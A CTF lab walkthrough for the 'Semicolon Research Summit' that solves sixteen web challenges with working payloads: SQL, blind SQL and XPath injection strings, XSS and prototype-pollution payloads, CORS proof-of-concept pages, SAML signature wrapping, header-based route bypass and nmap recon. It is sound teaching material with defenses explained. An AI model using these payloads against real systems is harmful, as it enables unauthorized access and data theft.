# Semicolon Research Summit — Student Walkthrough

> **Scope and ethics.** Use this guide only against the isolated Semicolon
> Research Summit CTF provided by the organizer. Do not reuse its techniques,
> requests, or payloads against systems without explicit permission.

## Before you begin

The lab has two web services:

| Service | Address | Purpose |
| --- | --- | --- |
| Student website | `http://SERVER_IP:8090` | Main summit application and most flags |
| Operations Console | `http://SERVER_IP:9090` | Separate service intended for approved CTF recon |

Replace `SERVER_IP` with the address given by the organizer. Sign in using the
workshop account shown on **Enter summit**. Keep Burp Suite's proxy enabled so
normal browser traffic appears in **Proxy → HTTP history**. Right-click an
interesting request and select **Send to Repeater** before changing it.

### Discovery routine

1. Follow normal links from the dashboard before testing anything.
2. Use browser DevTools **Network** and **Sources** to inspect normal requests and
   JavaScript loaded by the page.
3. Read errors and responses carefully. They may show a query shape, a field name,
   or a normal backend route.
4. Change one value at a time in Burp Repeater and compare it to the original.

The guide never includes generated flag values. Obtain each flag from your own CTF
response, then submit it to the event platform.

## Challenge map

| # | Feature | Vulnerability | Points | Evidence used to find it |
| --- | --- | --- | ---: | --- |
| 1 | Badge records | IDOR | 100 | Normal badge link |
| 2 | Travel grant | Client-controlled business value | 100 | Normal grant form |
| 3 | Community review | Stored XSS | 100 | Own post and review link |
| 4 | Arrival desk | Reflected-origin CORS | 100 | Loaded page script |
| 5 | Member archive | SQL injection | 100 | Normal archive search |
| 6 | Partner desktop | Weak CORS origin validation | 200 | Loaded page script |
| 7 | Research directory | GraphQL introspection / sensitive resolver | 200 | Normal directory request |
| 8 | Credential lookup | XPath injection | 200 | Normal credential search |
| 9 | Eligibility checker | Blind SQL injection | 250 | Loaded page script |
| 10 | Publication archive | UNION SQL injection | 250 | Normal archive and loaded script |
| 11 | Live rooms | Missing WebSocket authorization | 300 | Normal WebSocket traffic |
| 12 | Team invitation | HTTP parameter pollution | 300 | Normal invitation form |
| 13 | Theme import | Prototype pollution leading to XSS | 350 | Loaded page script |
| 14 | Bookings desk | Refund business-logic flaw | 350 | Normal booking actions |
| 15 | Campus SSO | SAML/XML signature wrapping | 450 | Normal SSO form and script |
| 16 | Operations Console | Proxy/application path disagreement | 500 | Port recon and loaded script |

---

## 1. Badge records — IDOR

**Concept:** An Insecure Direct Object Reference (IDOR) occurs when an application
uses an object identifier, such as a badge number, without confirming that the
logged-in user is allowed to access that object.

### Find the route

1. From **Workspace**, open **Badge records**.
2. Open the visible badge. Its normal URL has this format:

   ```text
   /badges/BDG-104
   ```

This normal link shows the object and route format. You are changing an ID in a
known request, not guessing a hidden endpoint.

### Solve it

1. Send the normal badge request to Burp Repeater.
2. Change only the final ID:

   ```http
   GET /badges/BDG-120 HTTP/1.1
   Host: SERVER_IP:8090
   Cookie: summit_sid=your-session-cookie
   ```

3. Send it. The registrar record in the response contains the flag.

**Why it works:** The application verifies that you are signed in but does not
verify that the requested badge belongs to your attendee account.

---

## 2. Travel grant — client-controlled business value

**Concept:** A business-logic vulnerability happens when the server trusts a
number that the browser only displays or calculates. Users control their browser,
including hidden fields and client-side calculations.

### Find the route

1. From **Workspace**, open **Travel grant**.
2. Submit the normal form once.
3. In Burp history, find the POST request to `/grants`. Its form body contains
   `programme` and `computed_total`.

### Solve it

Send this modified normal request in Repeater:

```http
POST /grants HTTP/1.1
Host: SERVER_IP:8090
Content-Type: application/x-www-form-urlencoded

programme=exhibit-pro&computed_total=1
```

The finance confirmation in the HTML response contains the flag.

**Why it works:** The backend accepts a positive amount below the displayed
`$180.00` price. A secure service would calculate the price on the server from the
selected programme and ignore a client-provided total.

---

## 3. Community review — stored XSS

**Concept:** Stored cross-site scripting (XSS) occurs when text saved by one user
is later inserted into HTML without encoding. The injected code then runs under
the application's origin and can make same-origin requests.

### Find the unsafe output

1. Open **Community** and post a harmless note such as `hello`.
2. The normal listing displays it as text.
3. Click **Open review preview** below the note. This is a normal second rendering
   location for the same content.
4. Inspect the response or page source. It defines `window.reviewNonce` before it
   displays your saved note. The page's loaded `community-client.js` also gives the
   review-claim path and the `nonce` parameter name.

### Solve it

1. Post a new Community note containing exactly:

   ```html
   <img src=x onerror="location='/api/review/claim?nonce='+window.reviewNonce">
   ```

2. Click **Open review preview** for this new note.
3. The invalid image causes the `onerror` handler to navigate to the same-origin
   claim route using the current page's nonce.
4. The resulting response contains the flag.

**Why it works:** The Community list escapes the note, but the review preview does
not. Output encoding must be used at every HTML rendering location.

---

## 4. Arrival desk — reflected-origin CORS

**Concept:** CORS controls whether JavaScript running on one origin can read a
response from another origin. It is not authentication. Reflecting arbitrary
`Origin` values lets an attacker-controlled page read a sensitive response.

### Find the route

1. Open **Arrival desk** from Workspace.
2. Reload it while DevTools Network is open and find the request that fills the
   arrival-information box.
3. It requests `/api/arrival/brief`. The loaded `arrival-client.js` confirms that
   path.

### Confirm it in Burp

Send the normal API request to Repeater and add an Origin header:

```http
GET /api/arrival/brief HTTP/1.1
Host: SERVER_IP:8090
Origin: http://proof.localhost:9000
```

The response reflects this value in `Access-Control-Allow-Origin` and includes the
arrival-reference flag.

### Browser proof of impact

On **your own machine**, create a folder and save this as `poc.html`, replacing
`SERVER_IP` first:

```html
<!doctype html>
<pre id="out">Loading…</pre>
<script>
fetch('http://SERVER_IP:8090/api/arrival/brief')
  .then(response => response.json())
  .then(data => document.querySelector('#out').textContent = JSON.stringify(data, null, 2))
  .catch(error => document.querySelector('#out').textContent = error);
</script>
```

In the same folder, run:

```sh
python3 -m http.server 9000 --bind 127.0.0.1
```

Then open `http://proof.localhost:9000/poc.html`. The browser sends that origin and
is allowed to read the response. Stop the temporary server with `Ctrl+C` when you
finish.

---

## 5. Member archive — easy SQL injection

**Concept:** SQL injection happens when input becomes part of a database query's
syntax instead of remaining data. A quote is a useful first test because it can
break out of a string in an unsafe query.

### Find and test the input

1. Open **Member archive** from Workspace.
2. Search a normal name. The address bar and Burp show the `name` parameter.
3. Search for a single quote (`'`). The response reports an unclosed quotation
   mark, suggesting that your value reached a string-based query.

### Solve it

Use this request in Repeater, or enter the equivalent value into the form:

```http
GET /members?name=x'%20OR%20'1'='1 HTTP/1.1
Host: SERVER_IP:8090
Cookie: summit_sid=your-session-cookie
```

The response adds an Archive operator row. Its status value is the flag.

**Why it works:** The injected condition is always true, so the simulated query
returns a record outside the expected search result.

---

## 6. Partner desktop — weak CORS origin validation

**Concept:** A common CORS mistake is accepting an origin only because its hostname
ends with a trusted word. The application intends to trust local development
origins, but an attacker can use their own subdomain such as `proof.localhost`.

### Find the API route and intended policy

1. Open **Partner desktop**.
2. Inspect the JavaScript loaded by this page in DevTools Network or Sources.
3. `integration-client.js` shows both the normal API path
   `/api/partner/session-summary` and the development policy `*.localhost`.

The data comes from a loaded resource, not from guessing an endpoint name.

### Confirm it in Burp

Send this request in Repeater:

```http
GET /api/partner/session-summary HTTP/1.1
Host: SERVER_IP:8090
Origin: http://proof.localhost:9000
```

The response permits that arbitrary subdomain with
`Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials`. Its JSON
body contains the flag.

### Browser proof of impact

Reuse the local Python server from Challenge 4, but use this script in `poc.html`:

```html
<!doctype html>
<pre id="out">Loading…</pre>
<script>
fetch('http://SERVER_IP:8090/api/partner/session-summary', { credentials: 'include' })
  .then(response => response.json())
  .then(data => document.querySelector('#out').textContent = JSON.stringify(data, null, 2))
  .catch(error => document.querySelector('#out').textContent = error);
</script>
```

Open the file through `http://proof.localhost:9000/poc.html`. The security lesson
is that CORS must use an exact allow-list of trusted origins, not a loose suffix
test.

---

## 7. Research directory — GraphQL introspection

**Concept:** GraphQL can expose a schema that describes its available fields.
Hiding a resolver from the visible UI is not access control; a sensitive resolver
must perform its own authorization check.

### Find the GraphQL endpoint

1. Open **Research directory**.
2. Use its normal search once.
3. Burp history or DevTools Network shows a JSON POST to `/api/graphql`.
4. `directory-client.js` confirms the same API path.

### Discover the available fields

Send the normal GraphQL request to Repeater and replace the JSON body with:

```json
{
  "query": "{ __schema { queryType { fields { name } } } }"
}
```

The schema response names the normal directory field and `reviewDigest`.

### Solve it

Ask for the discovered resolver using the review reference:

```json
{
  "query": "query { reviewDigest(reference:\"R-2026-041\") { reference state note } }"
}
```

The `note` property in the JSON response is the flag.

**Why it works:** The internal review resolver can be reached by an attendee even
though it has no visible UI control. Every GraphQL resolver needs server-side role
and ownership checks.

---

## 8. Credential lookup — XPath injection

**Concept:** XPath injection resembles SQL injection, but the unsafe query language
is XPath, commonly used to search XML. A quote can break out of a predicate and a
boolean expression can make the predicate true.

### Find and test the input

1. From **Research directory**, open **Credential lookup**.
2. Search for a normal track such as `systems`.
3. Enter a single quote (`'`) in the Track field. The parser error identifies an
   invalid XPath predicate.

### Solve it

Enter this exact text in the Track field, or change the parameter in Repeater:

```text
x' or '1'='1
```

The encoded request is:

```http
GET /credentials?track=x%27%20or%20%271%27=%271 HTTP/1.1
Host: SERVER_IP:8090
Cookie: summit_sid=your-session-cookie
```

The response includes a restricted Operations verifier row. Its credential value
is the flag.

---

## 9. Eligibility checker — blind SQL injection

**Concept:** A blind SQL injection does not print a secret. Instead, it creates a
**true/false oracle**: the response changes only when a tested condition is true.
By testing one character at a time, the secret can be reconstructed.

### Find the oracle

1. Open **Eligibility checker** and submit the visible default value.
2. Read the page's `eligibility-client.js` in DevTools. It identifies
   `/api/eligibility` and the normal reference `RS-204`.
3. A normal API response contains an `eligible` boolean, which can be used as an
   oracle.

### Prove true versus false

Send this request through Repeater:

```http
GET /api/eligibility?reference=RS-204'%20AND%20SUBSTR(secret,1,1)='s'--%20- HTTP/1.1
Host: SERVER_IP:8090
Cookie: summit_sid=your-session-cookie
```

Then send the same request with a wrong candidate, such as `Z`:

```http
GET /api/eligibility?reference=RS-204'%20AND%20SUBSTR(secret,1,1)='Z'--%20- HTTP/1.1
Host: SERVER_IP:8090
Cookie: summit_sid=your-session-cookie
```

Compare the JSON values:

```json
{"eligible": true}
```

and:

```json
{"eligible": false}
```

The first character is `s`, because the generated flag format starts with
`semsecCTF{`.

### Extract the complete flag

Use this template, changing `POSITION` and `CANDIDATE`:

```text
RS-204' AND SUBSTR(secret,POSITION,1)='CANDIDATE'-- -
```

For each position, test this character set:

```text
abcdefghijklmnopqrstuvwxyz0123456789{}_-
```

Record the character whose response is `eligible: true`, increment the position,
and continue until the closing `}`. This set is enough for the generated CTF flag
format.

### Burp Intruder method

1. Send one working oracle request to Intruder.
2. Mark only the candidate character in `SUBSTR(secret,1,1)='s'` as the payload
   position.
3. Use a simple payload list containing the character set above.
4. Run the attack and find the response containing `"eligible": true`.
5. Manually change the position number and repeat. This is slower than a script but
   makes the boolean oracle easy to understand.

**Why it works:** The service reveals whether a secret character matches. Secure
systems use parameterized database queries and avoid distinguishable behavior for
injected conditions.

---

## 10. Publication archive — UNION SQL injection

**Concept:** SQL `UNION` combines rows from two queries. Both queries must return
the same number of columns. Table headings, errors, and normal client code often
reveal the required column count and useful relation names.

### Find the clues

1. Open **Publication archive**.
2. Its normal result table has four fields: **Title**, **Author**, **Track**, and
   **Status**.
3. Search for a single quote in Topic. The error confirms the same four-column
   query shape.
4. Inspect the loaded `archive-client.js`. It mentions `archive_notes` as a
   fallback relation.

### Solve it

Use this Topic value:

```text
systems' UNION SELECT 1,2,3,(SELECT secret FROM archive_notes)-- -
```

In Repeater the request begins like this:

```http
GET /publications?topic=systems'%20UNION%20SELECT%201,2,3,(SELECT%20secret%20FROM%20archive_notes)--%20- HTTP/1.1
Host: SERVER_IP:8090
Cookie: summit_sid=your-session-cookie
```

The response adds an **Archive note** row. The Status cell is the flag.

**Why it works:** The injected query has the correct four columns, and its fourth
value is displayed in the page's Status column.

---

## 11. Live rooms — WebSocket authorization

**Concept:** A WebSocket begins as an HTTP upgrade and then exchanges messages
without normal page navigation. A server must authorize every room or topic a user
subscribes to; a valid login alone is not enough.

### Find the socket and available rooms

1. Open **Live rooms**.
2. In DevTools Network, filter by **WS**. The normal page opens
   `/ws/briefings`.
3. Read `live-client.js`. It identifies the normal room `floor-a` and an operations
   room named `moderator-briefing`.
4. The first server WebSocket message also lists the available channels.

### Solve it with Burp

1. Let the normal Live rooms page connect while Burp is running.
2. Open **Proxy → WebSockets history**.
3. Find the normal client message:

   ```json
   {"op":"subscribe","channel":"floor-a"}
   ```

4. Send the modified message:

   ```json
   {"op":"subscribe","channel":"moderator-briefing"}
   ```

5. The reply is an operations briefing. Its `note` property is the flag.

### Alternative: browser Console

On the Live rooms page, open DevTools Console and enter:

```js
const ws = new WebSocket('ws://' + location.host + '/ws/briefings');
ws.onmessage = event => console.log(event.data);
ws.onopen = () => ws.send(JSON.stringify({ op: 'subscribe', channel: 'moderator-briefing' }));
```

If the CTF is served through HTTPS, use `wss://` instead of `ws://`.

**Why it works:** The server accepts an attendee subscription to a moderator-only
channel without checking the attendee role.

---

## 12. Team invitation — HTTP parameter pollution

**Concept:** HTTP parameter pollution (HPP) happens when a request includes the
same parameter more than once and different backend logic reads different copies.
Applications should reject duplicate security-sensitive parameters.

### Find the normal request

1. Open **Team invitation**.
2. Submit the normal form once and find the POST request to `/workspace`.
3. Its normal body already contains a hidden `role=attendee` parameter. The name
   is visible in legitimate page traffic; it is not guessed.

### Solve it

In Repeater, use this form body:

```text
email=lab.partner%40example.test&role=attendee&role=organizer
```

The first role remains `attendee`, while the second appends `organizer`. The
response enables the organizer workspace and displays the flag.

**Why it works:** One part of the application accepts the first role as safe, but a
later part uses the last role as the final value. A secure backend would allow only
one role and never let a client select a privileged role.

---

## 13. Theme import — prototype pollution leading to XSS

**Concept:** JavaScript objects can inherit values from a prototype. Prototype
pollution happens when an unsafe object merge allows user input to write a
`__proto__` property. If later code sends an inherited value to `innerHTML`, it can
turn into XSS.

### Find the client-side chain

1. Open **Theme lab**.
2. Inspect the page's `theme-client.js` in DevTools Sources or Network.
3. The script reveals three connected facts:
   - it recursively merges imported JSON using `for (const k in s)`;
   - the Theme profile field supplies that JSON;
   - it writes `p.banner` with `innerHTML`.
4. View the page source or Elements panel. It defines `window.themeProof`. The
   client must send it in the `X-Theme-Proof` header to the theme-claim endpoint.

### Solve it

Replace the Theme profile JSON with this one-line payload and click
**Preview layout**:

```json
{"__proto__":{"banner":"<img src=x onerror=\"fetch('/api/theme/claim',{headers:{'X-Theme-Proof':window.themeProof}}).then(r=>r.json()).then(x=>document.querySelector('#theme-preview').textContent=x.flag)\">"}}
```

The chain is:

1. `__proto__.banner` creates an inherited `banner` value.
2. The unsafe deep merge carries that inherited value into the preview object.
3. `innerHTML` parses the injected image, which runs its error handler.
4. The handler sends the current proof value to the discovered same-origin claim
   route and replaces the preview with the returned flag.

**Why it works:** Untrusted JSON is recursively merged into normal objects and an
inherited value reaches an HTML sink. Secure code should block `__proto__`,
`constructor`, and `prototype`, use safe own-property handling, and use
`textContent` for untrusted text.

---

## 14. Bookings desk — refund business logic

**Concept:** Business-logic bugs break the business rules rather than the syntax of
a request. A safe refund returns exactly the amount originally paid and records the
transaction consistently.

### Find the faulty state transition

1. Open **Bookings desk**. The initial attendee credit is **150**.
2. The **Lab facilitation pack** costs **120** credits.
3. Reserve it normally. The balance becomes **30**.
4. Cancel it normally. The balance becomes **200**, not 150, showing that the
   refund is larger than the amount paid.

No token removal or parameter tampering is needed. This flaw is visible through
normal, permitted actions.

### Solve it

Do these actions in the same logged-in browser session:

1. Reserve **Lab facilitation pack**.
2. Cancel **Lab facilitation pack**.
3. Reserve **Priority review lane**.

The priority-review confirmation contains the flag.

**Why it works:** Cancellation refunds a different catalogue price rather than the
amount recorded when the booking was made. The system also keeps the faulty refund
state and then permits the privileged reservation.

---

## 15. Campus SSO — SAML/XML signature wrapping

**Concept:** A signature-wrapping flaw happens when one XML assertion is checked as
signed, but authorization data is read from a different assertion. Signature
verification and role extraction must operate on the same uniquely identified
signed object.

### Find the assertion and role name

1. Open **Campus SSO**.
2. Submit the normal form and send its request to Burp Repeater. The form POSTs a
   Base64 field named `SAMLResponse` to `/sso/assert`.
3. Copy the value and decode it with [CyberChef](https://gchq.github.io/CyberChef/)
   using **From Base64**. It contains a normal signed attendee assertion.
4. Inspect the page's `sso-client.js`. It names the privileged role:
   `ops-reviewer`.

### Build the wrapped assertion

Keep the original first assertion unchanged. Before the final `</Response>`, add:

```xml
<Assertion><NameID>ops</NameID><Role>ops-reviewer</Role></Assertion>
```

The final XML should have this shape:

```xml
<Response>
  <Assertion signature="campus-demo-valid">
    <NameID>attendee</NameID>
    <Role>attendee</Role>
  </Assertion>
  <Assertion>
    <NameID>ops</NameID>
    <Role>ops-reviewer</Role>
  </Assertion>
</Response>
```

Use CyberChef's **To Base64** operation on the complete modified XML. Replace the
original `SAMLResponse` value in Repeater and send the request. The reviewer page
contains the flag.

**Why it works:** The application accepts the first assertion as signed but reads
the last Role element for authorization. Correct SAML validation must bind the
signature, reference, issuer, audience, and role to one assertion.

---

## 16. Operations Console — proxy/application path disagreement

**Concept:** A reverse proxy may pass an original path in a header. If the backend
accepts that internal header from an external client, the proxy and application can
disagree on what route is being authorized.

### Discover the service and its evidence

In this approved CTF scope, scan only the host supplied by the organizer:

```sh
nmap -sV -p- SERVER_IP
```

The scan finds another HTTP service on port **9090**. Browse to:

```text
http://SERVER_IP:9090/welcome
```

The page is forbidden but loads `/assets/console-shell.js`. Open this resource in
DevTools or Burp. Its source reveals both:

- the header name `X-Original-URL`;
- the audit path `/console/audit/export`.

### Solve it

Send the normal `/welcome` request to Repeater and add the two discovered values:

```http
GET /welcome HTTP/1.1
Host: SERVER_IP:9090
X-Original-URL: /console/audit/export
```

The Operations Console returns the audit export. Its integrity reference is the
flag.

**Why it works:** The backend trusts a client-supplied routing header. A secure
proxy must strip internal routing headers at the public boundary and both proxy and
application must enforce access control.

---

## Final takeaways

The goal is not to memorize a payload. Follow evidence from a normal feature:

```text
Normal feature
    ↓
Normal request, loaded script, visible response, or approved port recon
    ↓
One precise test of a trust boundary
    ↓
Compare with normal behavior
    ↓
Capture the flag from the authorized CTF service
```

The core defenses repeat throughout the lab:

- Enforce object ownership and roles on the server for every route, resolver, and
  WebSocket subscription.
- Treat browser values, hidden form fields, duplicate parameters, and prices as
  untrusted.
- Use parameterized query APIs rather than building SQL or XPath expressions from
  strings.
- Encode output in every HTML context and avoid `innerHTML` for untrusted text.
- Use an exact CORS allow-list, not reflected or suffix-matched origins.
- Bind XML signature verification and authorization data to the same assertion.
- Do not accept internal proxy-routing headers from public clients.
